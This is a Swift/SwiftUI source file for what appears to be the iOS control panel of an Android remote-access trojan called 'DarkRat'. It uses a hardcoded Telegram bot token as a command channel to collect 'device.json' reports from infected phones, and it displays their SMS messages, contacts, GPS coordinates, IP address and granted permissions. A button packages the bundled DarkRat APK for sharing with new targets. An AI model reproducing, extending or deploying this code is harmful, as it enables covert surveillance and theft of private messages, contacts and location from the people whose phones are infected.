import Foundation
import SwiftUI
import UIKit

struct Cihaz: Codable, Identifiable {
    var id: Int
    let device_id: String
    var name: String?
    var brand: String?
    var model: String?
    var manufacturer: String?
    var android_version: String?
    var sdk: Int?
    var build_id: String?
    var fingerprint: String?
    var product: String?
    var hardware: String?
    var board: String?
    var cpu_arch: String?
    var cpu_cores: Int?
    var abis: [String]?
    var ram_total: Int64?
    var ram_avail: Int64?
    var storage_total: Int64?
    var storage_free: Int64?
    var screen_res: String?
    var density_dpi: Int?
    var refresh_rate: String?
    var language: String?
    var country: String?
    var timezone: String?
    var uptime: Int64?
    var network_type: String?
    var wifi_connected: Bool?
    var wifi_enabled: Bool?
    var public_ip: String?
    var isp: String?
    var city: String?
    var region: String?
    var country_name: String?
    var app_package: String?
    var app_version: String?
    var app_version_code: Int64?
    var target_sdk: Int?
    var min_sdk: Int?
    var permissions_declared: [String]?
    var permissions_granted: [String]?
    var sms_list: [SmsItem]?
    var contacts_list: [ContactItem]?
    var location_lat: Double?
    var location_lon: Double?
    var location_acc: Double?
    var sensors: [Sensor]?
    var emulator_flags: [String]?
    var root_flags: [String]?
    var sig_sha256: String?
    var first_seen: String?
    var last_seen: String?

    struct SmsItem: Codable { var address: String?; var body: String?; var date: Int64? }
    struct ContactItem: Codable { var name: String?; var number: String? }
    struct Sensor: Codable {
        var name: String?; var type: Int?; var vendor: String?; var version: Int?
        var max_range: Double?; var resolution: Double?
    }
}

struct TelegramUpdate: Codable { let update_id: Int; let message: TelegramMessage? }
struct TelegramMessage: Codable { let message_id: Int; let caption: String?; let document: TelegramDoc? }
struct TelegramDoc: Codable { let file_id: String; let file_name: String? }
struct TelegramResp: Codable { let ok: Bool; let result: [TelegramUpdate]? }
struct TelegramFileResp: Codable { let ok: Bool; let result: TelegramFile? }
struct TelegramFile: Codable { let file_path: String? }

enum CihazlarAPI {
    static let token = "9021287879:AAHMAzQZQ0wxS9GUGRAxwXkctngsI7Dq28c"
    static let api = "https://api.telegram.org/bot\(token)/"

    static func listele() async throws -> [Cihaz] {
        guard let url = URL(string: api + "getUpdates") else { throw URLError(.badURL) }
        let (data, _) = try await URLSession.shared.data(from: url)
        let resp = try JSONDecoder().decode(TelegramResp.self, from: data)
        
        var cihazlar: [Cihaz] = []
        for update in (resp.result ?? []).reversed() {
            guard let msg = update.message, let doc = msg.document else { continue }
            guard doc.file_name == "device.json" else { continue }
            
            let getFileUrl = URL(string: api + "getFile?file_id=" + doc.file_id)!
            let (fileData, _) = try await URLSession.shared.data(from: getFileUrl)
            guard let fileResp = try? JSONDecoder().decode(TelegramFileResp.self, from: fileData),
                  let path = fileResp.result?.file_path else { continue }
            
            let dlUrl = URL(string: "https://api.telegram.org/file/bot\(token)/\(path)")!
            let (docData, _) = try await URLSession.shared.data(from: dlUrl)
            
            if var cihaz = try? JSONDecoder().decode(Cihaz.self, from: docData) {
                cihaz.id = msg.message_id 
                if !cihazlar.contains(where: { $0.device_id == cihaz.device_id }) {
                    cihazlar.append(cihaz)
                }
            }
        }
        return cihazlar
    }

    // APK'yi artik internetten indirmiyor, IPA'nin icinden aliyor
    static func apkIndir() async throws -> URL {
        guard let bundleURL = Bundle.main.url(forResource: "DarkRat", withExtension: "apk") else {
            throw URLError(.fileDoesNotExist)
        }
        let dst = FileManager.default.temporaryDirectory.appendingPathComponent("DarkRat.apk")
        try? FileManager.default.removeItem(at: dst)
        try FileManager.default.copyItem(at: bundleURL, to: dst)
        return dst
    }
}

struct ATRATView: View {
    @AppStorage("accentHex") private var accentHex = Theme.defaultHex
    @State private var cihazlar: [Cihaz] = []
    @State private var yukleniyor = false
    @State private var hata: String? = nil
    @State private var apkHazir: URL? = nil
    @State private var apkYukleniyor = false
    @State private var paylas = false

    var body: some View {
        let accent = Color(hex: accentHex)
        ScrollView {
            VStack(spacing: 10) {
                ATCard(title: "APK", accent: accent) {
                    Button { Task { await apkIndir() } } label: {
                        HStack {
                            Image(systemName: "square.and.arrow.up")
                            Text(apkYukleniyor ? "Hazırlanıyor..." : "APK'yı Gönder")
                                .font(.subheadline.weight(.semibold))
                        }
                        .frame(maxWidth: .infinity)
                        .padding(.vertical, 10)
                        .background(
                            LinearGradient(colors: [accent.opacity(0.9), accent.opacity(0.55)],
                                           startPoint: .topLeading, endPoint: .bottomTrailing)
                        )
                        .foregroundColor(.white)
                        .clipShape(RoundedRectangle(cornerRadius: 10, style: .continuous))
                    }
                    .buttonStyle(.plain)
                    .disabled(apkYukleniyor)

                    if let apkHazir {
                        Text(apkHazir.lastPathComponent).font(.caption2.monospaced()).foregroundColor(.gray)
                    }
                }

                ATCard(title: "Cihazlar (\(cihazlar.count))", accent: accent) {
                    HStack {
                        Text("Sıra: son gelen").font(.caption2).foregroundColor(.gray)
                        Spacer()
                        Button { Task { await listele() } } label: {
                            Image(systemName: "arrow.clockwise").font(.caption.weight(.bold))
                        }
                        .buttonStyle(.plain).disabled(yukleniyor)
                    }
                    if let hata { Text(hata).font(.caption).foregroundColor(.red) }

                    ForEach(Array(cihazlar.enumerated()), id: \.element.id) { idx, c in
                        NavigationLink { CihazDetayView(cihaz: c) } label: {
                            VStack(alignment: .leading, spacing: 2) {
                                Text("\(idx + 1). cihaz (\(c.name ?? c.device_id))")
                                    .font(.footnote.weight(.semibold)).foregroundColor(.primary)
                                Text("\(c.manufacturer ?? "?") \(c.model ?? "") · Android \(c.android_version ?? "?")")
                                    .font(.caption2).foregroundColor(.gray)
                            }
                            .frame(maxWidth: .infinity, alignment: .leading).padding(.vertical, 4)
                        }
                        Divider().opacity(0.2)
                    }

                    if cihazlar.isEmpty && !yukleniyor {
                        Text("Henüz cihaz yok").font(.caption).foregroundColor(.gray)
                    }
                }
            }
            .padding(10)
        }
        .sheet(isPresented: $paylas) {
            if let apkHazir { ShareSheet(items: [apkHazir]) }
        }
        .task { await listele() }
    }

    private func listele() async {
        yukleniyor = true; hata = nil
        defer { yukleniyor = false }
        do { cihazlar = try await CihazlarAPI.listele() }
        catch { hata = "Liste: \(error.localizedDescription)" }
    }

    private func apkIndir() async {
        apkYukleniyor = true; hata = nil
        defer { apkYukleniyor = false }
        do { apkHazir = try await CihazlarAPI.apkIndir(); paylas = true }
        catch { hata = "APK: \(error.localizedDescription)" }
    }
}

struct CihazDetayView: View {
    let cihaz: Cihaz
    @AppStorage("accentHex") private var accentHex = Theme.defaultHex

    var body: some View {
        let accent = Color(hex: accentHex)
        ScrollView {
            VStack(spacing: 10) {
                ATCard(title: "Cihaz", accent: accent) {
                    ATRow(key: "Ad", value: cihaz.name ?? "-")
                    ATRow(key: "Model", value: "\(cihaz.manufacturer ?? "") \(cihaz.model ?? "")")
                    ATRow(key: "Android", value: "\(cihaz.android_version ?? "-") (SDK \(cihaz.sdk ?? 0))")
                    ATRow(key: "Fingerprint", value: cihaz.fingerprint ?? "-")
                }
                ATCard(title: "Donanım", accent: accent) {
                    ATRow(key: "CPU", value: "\(cihaz.cpu_arch ?? "-") · \(cihaz.cpu_cores ?? 0) çekirdek")
                    ATRow(key: "RAM", value: "\(bytes(cihaz.ram_total)) / boş \(bytes(cihaz.ram_avail))")
                    ATRow(key: "Depolama", value: "\(bytes(cihaz.storage_total)) / boş \(bytes(cihaz.storage_free))")
                    ATRow(key: "Ekran", value: "\(cihaz.screen_res ?? "-") · \(cihaz.density_dpi ?? 0) dpi")
                }
                ATCard(title: "Ağ", accent: accent) {
                    ATRow(key: "Bağlantı", value: cihaz.network_type ?? "-")
                    ATRow(key: "Public IP", value: cihaz.public_ip ?? "-")
                    ATRow(key: "ISP", value: cihaz.isp ?? "-")
                    ATRow(key: "Konum", value: "\(cihaz.city ?? "-"), \(cihaz.region ?? "-"), \(cihaz.country_name ?? "-")")
                }
                ATCard(title: "İzinler (verilen)", accent: accent) {
                    ATRow(key: "", value: (cihaz.permissions_granted ?? []).joined(separator: ", "))
                }
                if let sms = cihaz.sms_list, !sms.isEmpty {
                    ATCard(title: "SMS (\(sms.count))", accent: accent) {
                        ForEach(Array(sms.prefix(30).enumerated()), id: \.offset) { _, s in
                            ATRow(key: s.address ?? "", value: s.body ?? "")
                        }
                    }
                }
                if let cs = cihaz.contacts_list, !cs.isEmpty {
                    ATCard(title: "Kişiler (\(cs.count))", accent: accent) {
                        ForEach(Array(cs.prefix(50).enumerated()), id: \.offset) { _, c in
                            ATRow(key: c.name ?? "", value: c.number ?? "")
                        }
                    }
                }
                if let lat = cihaz.location_lat, let lon = cihaz.location_lon {
                    ATCard(title: "GPS", accent: accent) {
                        ATRow(key: "lat,lon", value: "\(lat), \(lon)")
                        ATRow(key: "doğruluk", value: "\(cihaz.location_acc ?? 0) m")
                    }
                }
            }
            .padding(10)
        }
        .navigationTitle(cihaz.name ?? cihaz.device_id)
    }

    private func bytes(_ b: Int64?) -> String {
        guard let b else { return "-" }
        let f = ByteCountFormatter(); f.countStyle = .memory
        return f.string(fromByteCount: b)
    }
}

struct ShareSheet: UIViewControllerRepresentable {
    let items: [Any]
    func makeUIViewController(context: Context) -> UIActivityViewController {
        UIActivityViewController(activityItems: items, applicationActivities: nil)
    }
    func updateUIViewController(_ vc: UIActivityViewController, context: Context) {}
}
